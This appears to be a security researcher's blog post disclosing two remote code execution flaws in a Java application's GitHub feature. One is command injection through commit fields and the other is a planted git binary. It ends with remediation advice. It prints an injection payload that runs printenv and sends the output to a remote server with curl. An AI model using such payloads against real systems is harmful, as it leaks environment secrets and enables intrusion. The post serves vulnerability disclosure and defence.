---
title:  "Remote Code Execution with GitHub Feature – Again"
layout: post
date:   2026-12-11
---

<a href="/remote-code-execution-with-github-feature/">Back in 2024</a>, I discovered a remote code execution vulnerability in a popular application used by many organizations. I had the opportunity to test it again this year and discovered multiple ways to achieve remote code execution.

## Returning to the Same Code Sink Years Later
Since I was already familiar with the application, I decided to start by downloading the latest compiled Java JAR files from the vendor's help site. I then used jadx to decompile them and reviewed the source code.

One of the more interesting features was the ability to execute native Git commands to interact with GitHub repositories and create pull requests.

While examining the classes responsible for constructing the Git commands, I came across the gitCommit method, which accepted two parameters without any input validation. Both the commit username and GPG signing key accepted arbitrary text values.

<figure>
  <img src="/assets/images/2026/os-command-injection-1.png">
  <figcaption>Figure 1 – Vulnerable parameters to OS Command Injection</figcaption>
</figure>

Reusing the same payload technique from my 2024 research to work around the Java `wrapQuotes…` method, I crafted the following payload for both vulnerable parameters.

```"Test";curl -X POST -d "`printenv`" "https://:remoteServer.com/"```

<figure>
  <img src="/assets/images/2026/os-command-injection-2.png">
  <figcaption>Figure 2 – The wrapQuotes method code remained the same for requiring double quotes</figcaption>
</figure>

<figure>
  <img src="/assets/images/2026/os-command-injection-3.png">
  <figcaption>Figure 3 – Set the vulnerable parameters to send environment variables to a remote server</figcaption>
</figure>

With the OS command injection payload set in the source control parameters, the next challenge was figuring out how to trigger the pull request functionality to force a Git commit.

### Pull Request to Trigger the OS Command Injection
With some help from AI and further source code analysis, I figured out the application configurations needed to show the Pull Request button. Once I clicked the Pull Request button, the application performed a Git commit, which triggered the injected commands and sent the web server's environment variables to my remote server.

<figure>
  <img src="/assets/images/2026/os-command-injection-4.png">
  <figcaption>Figure 4 – Confirmation Pull Request triggered command injection to send over environment variables</figcaption>
</figure>

## Planting a Malicious Git Executable in a GitHub Repository
While examining the source code, I noticed that the application allowed users to set a custom Git executable path (e.g. /opt/custom/git). The application checked whether the specified file existed and whether it was named git. This executable was then used to execute native Git commands.

After spending some time exploring this functionality, I came up with an idea: what if I could get the application to download repository files containing a custom Git executable?

I started by preparing a Git executable in a GitHub repository and ensuring that its executable permissions were preserved.
```bash
chmod +x git
git add git
git update-index --chmod=+x git
git commit -m "Upload git binary to repo"
git push
```

During testing, I discovered an interesting difference between the application's two Git implementations.

When configured to use the native Git implementation, the application only downloaded build manifest files from the GitHub repository to the web server's filesystem. However, when configured to use the Java implementation, the application relied on JGit, which downloaded all files in the repository.

This discovery gave me a way to upload the Git executable onto the web server. I could first switch the implementation to Java to download the repository contents, then switch back to the native implementation and update the executable path to point to the downloaded Git binary.

The final step was triggering the pull request functionality, which caused the application to execute the specified Git executable.

<figure>
  <img src="/assets/images/2026/git-binary-rce-1.png">
  <figcaption>Figure 5 – Malicious git binary in repository</figcaption>
</figure>

<figure>
  <img src="/assets/images/2026/git-binary-rce-2.png">
  <figcaption>Figure 6 – Set the implementation to java to use JGit</figcaption>
</figure>

<figure>
  <img src="/assets/images/2026/git-binary-rce-3.png">
  <figcaption>Figure 7 – Set the implementation back to native and set the executable to the malicious git binary</figcaption>
</figure>

<figure>
  <img src="/assets/images/2026/git-binary-rce-4.png">
  <figcaption>Figure 8 – Pull request used the malicious git binary to execute OS commands</figcaption>
</figure>

## Remediation
For the OS command injection vulnerability, I recommended implementing proper input validation on the vulnerable parameters, following the same approach the vendor had taken to address the issue in 2024.

For the malicious Git executable issue, I recommended modifying the JGit implementation to download and save only the build manifest files required by the application. The remaining files in the GitHub repository were unnecessary and should not be downloaded to the web server's filesystem.
